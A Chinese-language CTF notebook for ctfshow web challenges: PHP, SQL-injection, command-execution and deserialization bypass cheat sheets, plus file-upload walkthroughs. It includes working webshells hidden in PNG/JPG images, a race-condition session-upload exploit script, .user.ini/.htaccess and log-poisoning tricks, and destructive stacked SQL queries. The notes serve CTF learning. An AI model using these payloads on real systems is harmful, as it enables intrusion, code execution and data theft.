---
aliases:
  - "/knowledge/ctfshow/web/web%E5%85%A5%E9%97%A8/"
---
# 搭建服务器

```bash
if [ -f /usr/bin/curl ];then curl -sSO https://download.bt.cn/install/install_panel.sh;else wget -O install_panel.sh https://download.bt.cn/install/install_panel.sh;fi;bash install_panel.sh ssl251104
```

宝塔直接搭
或者纯净的服务器
```
sudo apt update && sudo apt install -y apache2 php libapache2-mod-php
```

```
<?php
	file_put_contents('1.txt', date('Y-m-d H:i:s') . ' ' . ($_GET['a'] ?? '') . PHP_EOL, FILE_APPEND);
?>
```
记得给文件加上权限
```
sudo chmod 777 /var/www/html
```
## 1) 安装 Nginx + PHP-FPM（推荐）

```plain
sudo apt update
sudo apt install -y nginx php-fpm php-cli php-curl php-mbstring php-xml php-zip
```

启动并设置开机自启：

```plain
sudo systemctl enable --now nginx
sudo systemctl enable --now php*-fpm
```

确认服务状态：

```plain
systemctl status nginx --no-pager
systemctl status php*-fpm --no-pager
```

***

## 2) 找到 PHP-FPM 的 socket 路径（避免版本不一致踩坑）

不同 Ubuntu 版本 PHP 版本不一样（比如 20.04 常见 7.4；22.04 常见 8.1），Nginx 配置里要填对 socket。

直接列出来：

```plain
ls -l /run/php/
```

你会看到类似：

* `php7.4-fpm.sock`
* `php8.1-fpm.sock`
* `php8.2-fpm.sock`

记住那个 `phpX.Y-fpm.sock` 的名字，后面要用。

***

## 3) 准备一个网站目录 + 测试 PHP 文件

```plain
sudo mkdir -p /var/www/1
sudo chown -R $USER:$USER /var/www/1
```

创建首页：

```plain
cat > /var/www/1/index.php <<'EOF'
<?php
echo "OK, PHP is working.\n";
phpinfo();
EOF
```

上线后建议删掉 `phpinfo()`（信息泄露），先测试用没问题。

***

## 4) 配 Nginx 站点（支持 PHP）

创建站点配置文件：

```plain
sudo tee /etc/nginx/sites-available/demo >/dev/null <<'EOF'
server {
    listen 80;
    server_name _;

    root /var/www/1;
    index index.php index.html;

    location / {
        try_files $uri $uri/ /index.php?$query_string;
    }

    location ~ \.php$ {
        include snippets/fastcgi-php.conf;

        fastcgi_pass unix:/run/php/php8.1-fpm.sock;
    }

    location ~ /\. {
        deny all;
    }
}
EOF
```

把上面这一行改成你机器真实的（根据第 2 步 `ls /run/php/`）：

```plain
fastcgi_pass unix:/run/php/php8.1-fpm.sock;
```

启用站点并重载：

```plain
sudo ln -sf /etc/nginx/sites-available/1 /etc/nginx/sites-enabled/1
sudo rm -f /etc/nginx/sites-enabled/default

sudo nginx -t
sudo systemctl reload nginx
```

***

## 5) 验证访问

本机验证：

```plain
curl -i http://127.0.0.1/
```

如果服务器有公网 IP，也可以：

```plain
curl -i http://YOUR_SERVER_IP/
```

看到 `OK, PHP is working.` 或 phpinfo 页面，就说明通了。

# 补充笔记整理

下面这部分是把之前分散记录的知识点按主题补进来，方便后面统一查。

## PHP 注入与语言特性

### 正则与类型绕过

- 正则整型注入常见思路：
  - 改变进制，例如以 `0` 开头转八进制
  - 改成数组
  - 添加换行
  - 利用类型转换
- 字符串场景下，可以尝试异常类型、奇怪地址、哈希碰撞类输入。
- 程序里很多匹配是先转换再匹配，要先看是否存在隐式类型转换。
- 正则里 `%00` 可以视作截断，但有些函数如 `strrev()` 可能把后面的内容翻转到前面。
- `.+?` 是非贪婪匹配，但如果开头第 0 位就不满足，可能整体不命中。
- 超长字符串时，某些正则对 100 万字符后的内容不会继续匹配。

### 变量、函数与全局环境

- `GLOBALS` 以数组形式保存全局变量。
- `$_SERVER['argv']` 可以拿命令行参数，有时能借 GET 参数进入。
- `gettext` 有别名 `_`，可以直接当函数调用。
- `call_user_func(a, b)` 本质上是调用 `a(b)`。
- `call_user_func()` 也可以配合数组或类方法使用。
- 没有参数的类方法可以用 `类名::函数名` 调用。
- 变量名会有转换规则：
  - 第一个非法字符会被转成下划线
  - 点和空格会被转成下划线
- `extract()`、`parse_str()` 可以把输入转成变量，经常能造成二次赋值绕过。
- 对变量名或变量值做限制时，可以尝试两次解析变量来绕过，例如把 `POST[X]` 放进 GET 再解析。
- 抓住双 `$$` 的标量赋值点。

### 文件、目录与读取函数

- `scandir()` 可以列当前目录。
- `FilesystemIterator` 可以遍历当前目录。
- `is_file()` 可结合包装器或伪协议绕过，不一定影响其他函数。
- `highlight_file()` / `show_source()` 不能处理数组。
- `readfile()`、`file_get_contents()`、`fgets()`、`file()`、`fopen()` 都是常见读文件函数。
- `copy()`、`rename()` 有时也能辅助拿到文件内容。
- `flag.php` 有时需要查看网页源代码而不是直接访问页面结果。

### 代码执行与构造

- 有 `eval()` 时优先考虑直接注入代码。
- `hex2bin()` 可用于把十六进制转成二进制字符串，从而构造代码。
- 哈希比较场景下，类型改变可能让结果变成 `null`。
- `null == null` 可用于宽松比较。
- 在变量后面加 `()` 时，可以考虑找类或异常类来接管调用。
- `create_function()` 可以动态创建函数。
- `}` 可以提前闭合代码块，后面接自己的语句。
- 善用注释 `/* ... */` 截断无用部分。
- 可以用 `ping`、DNSLog、二级域名等方式做结果外带。
- `ls /` 和 `cat /*` 是常见的最短探测方式。

### 命名空间与特殊写法

- PHP 默认命名空间是 `\`，有时函数名前加 `/` 可以干扰正则处理。
- `new ReflectionClass('xxx')` 可以根据字符串反射类。
- 可以尝试中文变量、特殊符号、弱比较和命名空间组合绕过。

### `is_numeric()` 绕过

1. 数组 + 十六进制

```text
j[]=58B
```

2. 利用空格或空字节

```text
j=1315%20
j=1315%00
```

3. 利用 PHP 比较时先转数值

```text
j=9999a
```

### 一些零散但常用的点

- `c=show_source(next(array_reverse(scandir(pos(localeconv())))));`
- `pos(localeconv())` 可以得到一个点。
- 限制字符串长度时，可以尝试再次引用自身。
- `array_slice()` 是“截取数组并返回新数组”，不是删除后返回被删元素。
- `show_source(next(array_reverse(scandir(pos(localeconv())))))` 这种链式写法要能快速识别。

## SQL 注入

### 基础思路

- 万能钥匙：

```sql
where username !='flag' and id = '' or 1=1 %23
```

- `%23` 在 URL 中相当于 `#`，后面会被当注释。
- `UNION` 可用于拼接第二个查询结果；如果第一部分为空，结果几乎全来自第二部分。
- 回显中如果要查 `flag`，可以用 `hex()`、`replace()`、`group_concat()` 等函数做绕过。

### 常见技巧

- 可能因为输出格式要求，需要补齐列数，例如 `1,password` 变成 `1,1,password`。
- `replace(查询语句,'旧','新')` 可用于替换敏感词。
- 无回显时考虑时间盲注，用 `if()` + `sleep()`。
- 空格被过滤时可替代为：
  - `%09`
  - `%0a`
  - `%0d`
  - `%0c`
  - `/**/`
  - `+`
  - 某些场景可试反引号或顿号
- `like` 可做模糊匹配，适合正则场景绕过。
- `where` 被禁用时，可尝试：
  - `group by`
  - `having`
  - `regexp`

### 数字过滤绕过

- 过滤数字时可用表达式替代：

```text
false               -> 0
true                -> 1
true+true           -> 2
floor(pi())         -> 3
ceil(pi())          -> 4
floor(pi())+true    -> 5
floor(pi())+floor(pi()) -> 6
floor(pi())+ceil(pi())  -> 7
ceil(pi())+ceil(pi())   -> 8
floor(pi())*floor(pi()) -> 9
floor(pi())*floor(pi())+true -> 10
```

- 过滤数字时还可以用 `char()` 和布尔表达式配合 ASCII 运算。

### 盲注截取技巧

- `ascii('str')` 只返回第一个字符的 ASCII。
- `right()` 可从右截取：

```sql
ascii(right('abc',2)) = 97
```

- `left()` 可以和 `reverse()` 配合：

```sql
ascii(reverse(left('abc',2))) = 97
```

### 信息收集语句

```sql
select group_concat(table_name) from information_schema.tables where table_schema=database();
select group_concat(column_name) from information_schema.columns where table_name='ctfshow_user';
```

### 堆叠与重建

- 可以用堆叠查询删表、建表、插数据来重置环境：

```sql
drop table ctfshow_user;
create table ctfshow_user(`username` varchar(20),`pass` varchar(20));
insert ctfshow_user values('1','2');
```

- 可以交换字段名做逻辑绕过：

```sql
alter table ctfshow_user change `username` `passw2` varchar(100);
alter table ctfshow_user change `pass` `username` varchar(100);
alter table ctfshow_user change `passw2` `pass` varchar(100);
```

- 括号受限时，可把 `varchar()` 改成 `text`。

### 其他补充

- `ffifdyop` 的 MD5 常被拿来做万能密码场景。
- `mysql` 是弱类型比较，比较前会先做类型转换。
- PHP 里 `$row[0]` 可以覆盖预期输出。
- 没有空格时，可以尝试把元素用括号包起来。
- 测试过滤时先用 `1,2,3` 定位，再一个个命令试。

## 反序列化

### 总体思路

- 总思路：通过控制序列化类的属性和魔术方法，触发目标行为。
- 调试本地环境时可以用：

```bash
php -S localhost:8000 -c "D:\php-8.4.7-nts-Win32-vs17-x64\php.ini"
```

### 常见魔术方法

- `__construct()`：对象创建时调用
- `__destruct()`：对象销毁时调用
- `__sleep()`：`serialize()` 时调用
- `__wakeup()`：`unserialize()` 时调用
- `__unserialize()`：新版本反序列化入口
- `__invoke()`：对象当函数调用时执行
- `__toString()`：对象转字符串时执行
- `__get()` / `__set()`：属性读写时执行
- `__call()`：调用不存在的方法时执行
- `__clone()`：对象克隆时执行

### Session 与处理器

- `$_SESSION` 是保存站点全局会话数据的变量。
- `session_start()` 用于开启会话。
- `php` 和 `php_serialize` 是两种不同的 session 序列化处理器：
  - `php`：`键名|序列化值`
  - `php_serialize`：整个数组整体序列化
- 可用：

```php
ini_set('session.serialize_handler','php_serialize');
```

- 找 cookie 写入 session 的地方时，要确认有没有 base64。
- 注意不同文件里处理器可能不同。

### 常见利用点

- `serialize()` 后面多跟几个字符可能会报错，但不一定影响反序列化结果。
- `__destruct()` 不需要手动调用，只要成功反序列化出对象，销毁时就会触发。
- 被 session 保存的对象，在 session 反序列化时也可能被自动全部触发。
- 题目有替换逻辑时，可以通过“长度不变但替换后长度变化”的方式做逃逸。
- `&` 可以把两个变量绑定到同一块内存地址。
- `file_get_contents('php://input')` 常用于拿原始 POST 数据，注意 `application/x-www-form-urlencoded` 或 raw。
- 可以通过破坏序列化结构但保留类名，绕过一些浅层判断。
- 链子被过滤时，换另一条同框架 Gadget Chain。

### PhAR 相关

- PhAR 反序列化敏感函数很多，常见包括：
  - `file_exists`
  - `is_file`
  - `fopen`
  - `readfile`
  - `file_get_contents`
  - `copy`
  - `unlink`
  - `md5_file`
  - `sha1_file`
  - `hash_file`
  - `getimagesize`
  - `exif_imagetype`
- `Phar::getMetadata()` 会自动反序列化元数据。
- 可以利用条件竞争，在上传和读取 phar 的时间差里触发。

### Python 补充

- Python 里序列化与反序列化常见是：
  - `pickle.dumps()`
  - `pickle.loads()`
- 有时可以借反序列化拿到反弹 shell。

## 命令执行

### 空格与分隔符绕过

- 空格过滤时可尝试：
  - `%09`
  - `%0a`
  - `%0d`
  - `%0c`
  - `/**/`
  - `+`
  - `${IFS}`
  - `$IFS$1`
  - `[$(IFS)]`
- 命令截断常用：
  - `;`
  - `%0a`
  - `&`
  - `||`

### 文件读取与伪协议

- `php://filter/read=convert.base64-encode/resource=flag.php`
- `data://text/plain,xxx` 可以让解释器把逗号后内容当正文。
- `get_defined_vars()` 可以拿到当前所有变量，再配合 `array_pop()`、`next()` 绕过参数限制。
- `include`、`file_get_contents`、`highlight_file`、`show_source` 都能用于读文件。

### 常见执行函数与等价替换

- `system()`、`passthru()`、`shell_exec()` 常互相替代。
- `eval()` 没有回显时，可以先 `echo` 再执行。
- `shell_exec = system` 在很多题里能直接替换使用。

### Shell 小技巧

- `1>/dev/null` 表示把标准输出重定向到空设备。
- `uniq`：去除相邻重复行。
- `grep`：搜文件内容，可配 `-i`、`-v`、`-n`、`-c`、`-r`、`-E`。
- `mv`：换文件名后再看。
- `pwd`：看当前绝对路径。
- `ls / -1`：单列输出根目录。

### 临时文件与上传利用

- 上传文件常见临时位置：
  - Linux：`/tmp/phpXXXXXX`
  - Windows：`C:\Users\zuziyi\AppData\Local\Temp\phpXXXX.tmp`
- 可通过上传后在临时目录定位文件，再交给解释器执行：

```bash
sh /tmp/xxx
php /tmp/xxx
python /tmp/xxx
```

- 直接执行脚本时，脚本头常见：

```sh
#!/bin/sh
```

### 无字母数字与特殊构造

- `echo $(())` 的结果是 `0`
- `$((~$(())))` 是 `-1`
- 利用位运算和算术展开可以在无数字、无字母场景拼值
- `${_}` 代表上一次命令执行的结果

### 目录枚举与 open_basedir 绕过

- `scandir()` 被过滤可以试 `glob()`
- 两种常见目录读取方式：

```php
print_r(scandir(dirname('__FILE__')));
$a = new DirectoryIterator('glob:///*'); foreach($a as $f){ echo $f->__toString()." "; }
```

- `glob://` 在某些 `open_basedir` 场景下不受限制。
- 还可用：

```php
if ($b = opendir("glob:///*")) {
    while (($file = readdir($b)) !== false) {
        echo $file . "\n";
    }
    closedir($b);
}
```

### 输出抢占与日志污染

- 可以用 `exit` / `die` 提前终止，避免后面过滤。
- 可以用输出缓冲抢内容：

```php
$ss = ob_get_contents();
ob_end_clean();
echo $ss;
```

- 日志污染常见思路：
  - 先在 UA 头里注入
  - 再 `include /var/log/nginx/access.log`
- 前提是目标能执行被包含的文件。

### 数据库配合读取文件

```php
try {
    $dbh = new PDO('mysql:host=localhost;dbname=ctftraining', 'root', 'root');
    foreach ($dbh->query('select load_file("/flag36.txt")') as $row) {
        echo ($row[0]) . "|";
    }
    $dbh = null;
} catch (PDOException $e) {
    echo $e->getMessage();
    exit(0);
}
```

### 其他零散点

- `include/require` 可以直接执行 PHP 文件。
- 有些扩展也会间接执行外部程序，例如：
  - `imagick`
  - `ffmpeg` 相关扩展
- `var_dump(get_defined_vars())` 可以拿当前所有变量。
- `str_repeat()` 被过滤时，有时可用 `sprintf()` 顶替部分构造。
- `explode()` / `str_split()` 在数组和字符串切换时很有用。

# 文件上传
注意windows的ntfs流，可以通过::$DATA绕过

## 153

![1760265551681-6b8b4759-2bec-4e7f-b17b-4b33776b442d.png](1760265551681-6b8b4759-2bec-4e7f-b17b-4b33776b442d-811690.png)

直接告诉你后端有检验

先上传一个php尝试一下

![1760265757293-90670006-6483-4ba3-8b4c-9410d03e7097.png](1760265757293-90670006-6483-4ba3-8b4c-9410d03e7097-311942.png)

直接上传不上去

![1760265820023-36cff214-6eba-4975-a647-9289062e2cf6.png](1760265820023-36cff214-6eba-4975-a647-9289062e2cf6-595618.png)

把前端代码改成php，看看行不行

![1760265865709-12c10a1c-0354-49a1-adc4-30d65be8b698.png](1760265865709-12c10a1c-0354-49a1-adc4-30d65be8b698-961542.png)

上传失败了，说明后端存在检验\
![1760265994531-5c2f353a-afa4-4437-a5f8-eb876cd562ff.png](1760265994531-5c2f353a-afa4-4437-a5f8-eb876cd562ff-997811.png)\
上传一下，说明png格式也不行，继续尝试

是不是对文件前缀有检测，找一个png头

01editor打开一个png

![1760266094129-645b8966-9dce-4412-9334-147f56da0877.png](1760266094129-645b8966-9dce-4412-9334-147f56da0877-686851.png)

复制一下前缀，再次输入

![1760266163422-b9d506e8-0438-4c94-a2aa-c2236a574df4.png](1760266163422-b9d506e8-0438-4c94-a2aa-c2236a574df4-475407.png)

还是不行。。。

是不是对hex没有复制进去？

png前缀是前四个，继续更新

![1760266254489-e466f65d-6470-4d45-8815-453d2aa1505a.png](1760266254489-e466f65d-6470-4d45-8815-453d2aa1505a-304701.png)\
保持png的前缀一样，再次尝试

![1760266473431-5f569f50-965b-4653-a2ae-56e87c0d262c.png](1760266473431-5f569f50-965b-4653-a2ae-56e87c0d262c-158841.png)

复制进去，回显变了，但是没成功，看起来前缀是8个字符

直接送一个png进去看看区别在哪里

![1760266690431-f7510788-7fff-484b-ade1-ed3bca5cd15c.png](1760266690431-f7510788-7fff-484b-ade1-ed3bca5cd15c-061400.png)

发送成功，尝试一下后缀能不能控制

后缀改成php试一试，发现不行

![1760266768133-843e3a77-c7e1-492b-aeb8-19d100814cdb.png](1760266768133-843e3a77-c7e1-492b-aeb8-19d100814cdb-225520.png)

再次尝试中断能不能成功

![1760266821356-fee5741f-8325-4466-be1c-e79bf64f7f7b.png](1760266821356-fee5741f-8325-4466-be1c-e79bf64f7f7b-392027.png)

php和png中间加一个hex为0的值，发现还是不行

尝试一下后缀为phP

![1760266868356-13b88736-dd70-4c64-99ce-269f3468b5e7.png](1760266868356-13b88736-dd70-4c64-99ce-269f3468b5e7-334021.png)

成功，但是不能解析

![1760266922013-1df86504-dfd1-4977-8cb9-96a5c98ad66e.png](1760266922013-1df86504-dfd1-4977-8cb9-96a5c98ad66e-354828.png)

发现/upload也能打开，而且有值，看眼为什么

![1760267021196-84003ae7-9b6d-4fbc-ae6d-0ba0f35df69e.png](1760267021196-84003ae7-9b6d-4fbc-ae6d-0ba0f35df69e-732215.png)

发现php存在一个配置文件.user.ini，在当前目录下存在php文件的时候会触发，出发间隔为300秒

![1760267163856-dd272907-4ab6-4bc0-b673-4a666e6234f7.png](1760267163856-dd272907-4ab6-4bc0-b673-4a666e6234f7-441514.png)

查看ini文件，发现有文件包含的函数可以使用

只需要写一个ini文件保存为.user.ini

```cpp
auto_append_file=upload/f3ccdd27d2000e3f9255a7e3e2c48800.jpg
```

直接上传一个ini文件即可，查看网站源代码：

```cpp
layui.use('upload', function(){
  var upload = layui.upload;
   
  //执行实例
  var uploadInst = upload.render({
    elem: '#upload' //绑定元素
    ,url: '/upload/' //上传接口
    ,done: function(res){
    	if(res.code==0){
    		$("#result").html("文件上传成功，路径："+res.msg);
    	}else{
    		$("#result").html("文件上传失败，失败原因："+res.msg);
    	}
      
    }
    ,error: function(){
      $("#result").html("文件上传失败");
    }
  });
});
```

看到没有限制，说明前端的限制过了就行

![1760267458953-720931ac-b268-42be-a59f-0942b0ab12ee.png](1760267458953-720931ac-b268-42be-a59f-0942b0ab12ee-976691.png)

直接删去png限制

![1760267533034-04f8cd62-299e-4e9e-ab86-fbce1423d517.png](1760267533034-04f8cd62-299e-4e9e-ab86-fbce1423d517-699668.png)

上传失败，将Content-Type改成image/png![1760267569418-2581fb13-1c82-4f19-baae-7d8df7f0758e.png](1760267569418-2581fb13-1c82-4f19-baae-7d8df7f0758e-911059.png)

上传成功

直接传一个1.txt上去

![1760267659700-dc84ba13-3e37-4fa4-82e2-353f915d8f75.png](1760267659700-dc84ba13-3e37-4fa4-82e2-353f915d8f75-062900.png)

访问/upload，即ini配置生效的地方

会卡一下，重新加载ini文件,实在不行重新开一下靶场

![1760268646027-45a215c5-ad9a-431f-bc9a-67b2f51c2c7a.png](1760268646027-45a215c5-ad9a-431f-bc9a-67b2f51c2c7a-671521.png)

注入成功，下班

## 154

直接抄上一题，发现.user.ini可以注入，但是txt注入不成功

那就改前缀

改完前缀发现能注入，但是加上php代码就注入不了了

![1760271248050-afef34a1-5df1-41ff-b7e5-30ebda7e6f71.png](1760271248050-afef34a1-5df1-41ff-b7e5-30ebda7e6f71-370409.png)

只写php三个字，发现也不行

phP可以注入，那就使用php的短标签

### <font style="color:rgb(0, 0, 0);">1. 基本短标签形式</font>

最常见的短标签是 `<?` 和 `?>`，用于替代标准的 `<?php` 和 `?>`：

**php**

```php
<?
echo "这是使用短标签的PHP代码";
?>
```

### <font style="color:rgb(0, 0, 0);">2. 输出短标签</font>

还有一种专门用于输出变量或表达式的短标签 `<?=`，它等价于 `<?php echo`：

**php**

```php
<?= $variable ?>
<?= "Hello, World!" ?>
```

## 155

同上，主要是对文件类型进行检测（Content-Type）

## 156

过滤方括号（\[]），直接用大括号代替就行，其他同上

## 157

过滤；，但是众所周知php中最后一个分号是不需要加的，所以直接写就是了

## 158

同上

## 159

发现不让用括号，那么肯定是那几个语言结构

尝试一下日志污染能不能行

```cpp
$a='/var/lo'.'g/nginx/access.lo'.'g';//日志路径
//在log之中加上.防止被过滤
include $a
```

继续检查什么问题，发现是有一个分号，那就放在一个句子里面运行

直接UA头注入进去就行了

## 160

过滤空格，只需要先设置为1，然后在hex中间把31改成0d就可以了。

其他同上

## 161

![1760329108175-cc514338-4c51-4cc8-bc09-13f87b78435c.png](1760329108175-cc514338-4c51-4cc8-bc09-13f87b78435c-352520.png)

*正常png文件都上传不上去，你是人啊？*

绕过前端尝试jpg方式，发现也不行

有两种可能，第一种是对文件进行了二次渲染，第二种可能是进行了文件大小的判定

传入一个正常的照片，还是不行

尝试一下gif的头，发现可以注入

![1760329498821-3dd574d8-e2d9-4743-a084-ea1455f6e3bb.png](1760329498821-3dd574d8-e2d9-4743-a084-ea1455f6e3bb-349837.png)

注意头是GIF89a

*png文件，gif文件头能绕过，也是没谁了。。。*

继续之前的.user.ini上传，使用之前的日志污染，注意将include和地址之间的空格使用0d替换

蚁剑一抓结束

## 162

内容中过滤了.，只需要传入不需要点的

.user.ini之中直接删去包含的文件名称，使用不带.的文件名，之后注入的文件不需要使用.就能保存在服务器中。

一种做法是找一个网址转换为长网址，访问就会放回一行木马

正常应该是通过session访问，尝试一下

<https://www.freebuf.com/vuls/202819.html>

发现.user.ini中要求包含的文件必须是静态文件，但是变量是动态的，所以不能包含，但是在调用后使用文件可以使用

过滤了以下内容

```cpp
.  [  {  (  
```

确定了以后就可以确定1中的内容是什么了

```cpp
<?=include "/tmp/session"?>
```

session储存在/tep/sess\_\*\*\*中

\*\*\*为session名字

```cpp
import requests
import threading
session=requests.session()
sess='yu22x'
url1="http://f275f432-9203-4050-99ad-a185d3b6f466.chall.ctf.show/"
url2="http://f275f432-9203-4050-99ad-a185d3b6f466.chall.ctf.show/upload"
data1={
	'PHP_SESSION_UPLOAD_PROGRESS':'<?php system("tac ../f*");?>'
}
file={
	'file':'yu22x'
}
cookies={
	'PHPSESSID': sess
}

def write():
	while True:
		r = session.post(url1,data=data1,files=file,cookies=cookies)
def read():
	while True:
		r = session.get(url2)
		if 'flag' in r.text:
			print(r.text)
			
threads = [threading.Thread(target=write),
       threading.Thread(target=read)]
for t in threads:
	t.start()

```

## 163

同上，但是上传的1会秒删

## 164

直接给一个代码方便注入

```cpp
<?php
$p = array(
    0xa3,
    0x9f,
    0x67,
    0xf7,
    0x0e,
    0x93,
    0x1b,
    0x23,
    0xbe,
    0x2c,
    0x8a,
    0xd0,
    0x80,
    0xf9,
    0xe1,
    0xae,
    0x22,
    0xf6,
    0xd9,
    0x43,
    0x5d,
    0xfb,
    0xae,
    0xcc,
    0x5a,
    0x01,
    0xdc,
    0x5a,
    0x01,
    0xdc,
    0xa3,
    0x9f,
    0x67,
    0xa5,
    0xbe,
    0x5f,
    0x76,
    0x74,
    0x5a,
    0x4c,
    0xa1,
    0x3f,
    0x7a,
    0xbf,
    0x30,
    0x6b,
    0x88,
    0x2d,
    0x60,
    0x65,
    0x7d,
    0x52,
    0x9d,
    0xad,
    0x88,
    0xa1,
    0x66,
    0x44,
    0x50,
    0x33
);



$img = imagecreatetruecolor(32, 32);

for ($y = 0; $y < sizeof($p); $y += 3) {
    $r = $p[$y];
    $g = $p[$y + 1];
    $b = $p[$y + 2];
    $color = imagecolorallocate($img, $r, $g, $b);
    imagesetpixel($img, round($y / 3), 0, $color);
}

imagepng($img, '3.png');  //要修改的图片的路径
/* 木马内容
<?$_GET[0]($_POST[1]);?>
 */

?>
```

它可以伪装一个png方便注入

到时候直接注入就行，获取回显把png下载下来就行

## 165

png直接上传不上去了。。。

上传一个jpg，发现有一行代码：

CREATOR: gd-jpeg v1.0 (using IJG JPEG v80), default quality

![1760346408341-8b7b7942-770a-4a23-95ab-1750cd0a22c1.png](1760346408341-8b7b7942-770a-4a23-95ab-1750cd0a22c1-196198.png)

说明进行了jpg的二次渲染

```cpp
<?php
    $miniPayload = "<?php system('tac f*');?>";


    if(!extension_loaded('gd') || !function_exists('imagecreatefromjpeg')) {
        die('php-gd is not installed');
    }

    if(!isset($argv[1])) {
        die('php jpg_payload.php <jpg_name.jpg>');
    }

    set_error_handler("custom_error_handler");

    for($pad = 0; $pad < 1024; $pad++) {
        $nullbytePayloadSize = $pad;
        $dis = new DataInputStream($argv[1]);
        $outStream = file_get_contents($argv[1]);
        $extraBytes = 0;
        $correctImage = TRUE;

        if($dis->readShort() != 0xFFD8) {
            die('Incorrect SOI marker');
        }

        while((!$dis->eof()) && ($dis->readByte() == 0xFF)) {
            $marker = $dis->readByte();
            $size = $dis->readShort() - 2;
            $dis->skip($size);
            if($marker === 0xDA) {
                $startPos = $dis->seek();
                $outStreamTmp = 
                    substr($outStream, 0, $startPos) . 
                    $miniPayload . 
                    str_repeat("\0",$nullbytePayloadSize) . 
                    substr($outStream, $startPos);
                checkImage('_'.$argv[1], $outStreamTmp, TRUE);
                if($extraBytes !== 0) {
                    while((!$dis->eof())) {
                        if($dis->readByte() === 0xFF) {
                            if($dis->readByte !== 0x00) {
                                break;
                            }
                        }
                    }
                    $stopPos = $dis->seek() - 2;
                    $imageStreamSize = $stopPos - $startPos;
                    $outStream = 
                        substr($outStream, 0, $startPos) . 
                        $miniPayload . 
                        substr(
                            str_repeat("\0",$nullbytePayloadSize).
                                substr($outStream, $startPos, $imageStreamSize),
                            0,
                            $nullbytePayloadSize+$imageStreamSize-$extraBytes) . 
                                substr($outStream, $stopPos);
                } elseif($correctImage) {
                    $outStream = $outStreamTmp;
                } else {
                    break;
                }
                if(checkImage('payload_'.$argv[1], $outStream)) {
                    die('Success!');
                } else {
                    break;
                }
            }
        }
    }
    unlink('payload_'.$argv[1]);
    die('Something\'s wrong');

    function checkImage($filename, $data, $unlink = FALSE) {
        global $correctImage;
        file_put_contents($filename, $data);
        $correctImage = TRUE;
        imagecreatefromjpeg($filename);
        if($unlink)
            unlink($filename);
        return $correctImage;
    }

    function custom_error_handler($errno, $errstr, $errfile, $errline) {
        global $extraBytes, $correctImage;
        $correctImage = FALSE;
        if(preg_match('/(\d+) extraneous bytes before marker/', $errstr, $m)) {
            if(isset($m[1])) {
                $extraBytes = (int)$m[1];
            }
        }
    }

    class DataInputStream {
        private $binData;
        private $order;
        private $size;

        public function __construct($filename, $order = false, $fromString = false) {
            $this->binData = '';
            $this->order = $order;
            if(!$fromString) {
                if(!file_exists($filename) || !is_file($filename))
                    die('File not exists ['.$filename.']');
                $this->binData = file_get_contents($filename);
            } else {
                $this->binData = $filename;
            }
            $this->size = strlen($this->binData);
        }

        public function seek() {
            return ($this->size - strlen($this->binData));
        }

        public function skip($skip) {
            $this->binData = substr($this->binData, $skip);
        }

        public function readByte() {
            if($this->eof()) {
                die('End Of File');
            }
            $byte = substr($this->binData, 0, 1);
            $this->binData = substr($this->binData, 1);
            return ord($byte);
        }

        public function readShort() {
            if(strlen($this->binData) < 2) {
                die('End Of File');
            }
            $short = substr($this->binData, 0, 2);
            $this->binData = substr($this->binData, 2);
            if($this->order) {
                $short = (ord($short[1]) << 8) + ord($short[0]);
            } else {
                $short = (ord($short[0]) << 8) + ord($short[1]);
            }
            return $short;
        }

        public function eof() {
            return !$this->binData||(strlen($this->binData) === 0);
        }
    }
?>
用法  php exp.php a.png

```

主要问题是找一个png能运行出来的，问题是我找不到。。。

*难受*

*成功率感人啊*

## 166

要我们上传zip格式，但是返回的是text/html格式

有可能是文件包含

直接在zip文件最后加上代码就可以注入

## 167

有个奇怪的提示httpd

说明上传htaccess文件

<code>_<font style="color:rgba(0, 0, 0, 0.85);">.htaccess</font>_</code>*<font style="color:rgba(0, 0, 0, 0.85);background-color:rgb(249, 250, 251);"> 是一个用于配置 Web 服务器（主要是 Apache）的</font>\_\_**<font style="background-color:rgb(249, 250, 251);">分布式配置文件</font>***

*<font style="color:rgba(0, 0, 0, 0.85);background-color:rgb(249, 250, 251);">允许网站开发者在不修改服务器主配置文件（如</font>*<code>_<font style="color:rgba(0, 0, 0, 0.85);">httpd.conf</font>_</code>*<font style="color:rgba(0, 0, 0, 0.85);background-color:rgb(249, 250, 251);">）的情况下，对特定目录（及子目录）的服务器行为进行自定义设置。</font>*

<font style="color:rgba(0, 0, 0, 0.85);background-color:rgb(249, 250, 251);">看眼源代码，发现能上传jpg文件</font>

![1760351038829-c8d6de8d-53f2-412e-b5f9-8321ab95d033.png](1760351038829-c8d6de8d-53f2-412e-b5f9-8321ab95d033-560661.png)

同样的方法，更改前端抓上传的包

同样的，更改content-type为image/jpeg

先上传一个.htaccess文件

```cpp
AddType application/x-httpd-php .jpg
```

这个文件的意思是将所有的jpg文件当成php解析

上传刚才的二次渲染的文件，注入成功

## 168

看眼源代码，发现可以上传png

上传随便一个png抓包，发现能以php的形式上传，但是访问不了，搞不清楚是删了还是没有权限

蚁剑连接，找一下flag就行

## 169

发一个随便png包，返回null

这样发包能注入，内容为空

![1760352254241-c9b613ca-b073-46e9-a7ba-465247bb0cd4.png](1760352254241-c9b613ca-b073-46e9-a7ba-465247bb0cd4-802573.png)、

过滤了<        \_  逆天\_

auto\_append\_file=php://input尝试一下也不行

*这个会在index.php文件执行过后执行POST中的源代码*

但是前提是有php文件执行

但是传入auto\_append\_file=/var/log/nginx/access.log   日志污染可以

刚才传入了一个空文件，虽然没有php代码，但是是php后缀，也会执行

所以直接传入一个index.php文件，是什么不要紧，只要传进去了就可以

网页直接传进去不行，但是BP就可以，不知道为什么

## 170

同上

# 反序列化

总思路：通过控制序列化的类方法的属性进行需要的操作

在查看自己使用的包的时候应该使用php -S localhost:8000 -c "D:\php-8.4.7-nts-Win32-vs17-x64\php.ini"

对于php内置程序进行打开

## 254

和反序列化没什么关系

## 255

新建一个相同的序列化文件输入到cookie中，因为他需要读取一个cookie，所以在vip更改为true后直接保存cookie即可

## 256

注意class内部的判断

## 257

更改class内部的函数指向，直接指向后门函数

## 258

子啊有正则判断的时候可以在序列化中加入+等字符，意义不变即可

## 259

可以使用nc对于自己的程序进行抓包来查看自己的包

使用SoapClient进行模拟上传的包，对其进行反序列化然后上传

可以控制ua和soapaction，可以对ua进行添加\r\n进行绕过

content-type使用application/x-www-form-urlencoded，表示数据为表单格式，可以对其进行修改（经常使用的POST）

HTTP\_X\_FORWARDED\_FOR是传入访问的ip，可以伪造，加在ua头中间，content-type前面

使用时写X-Forwarded_for:127.0.0.1

## 260

字符串序列化就是他本身

## 261

当使用 unserialize() 函数反序列化对象时，\_\_unserialize() 方法会被自动调用

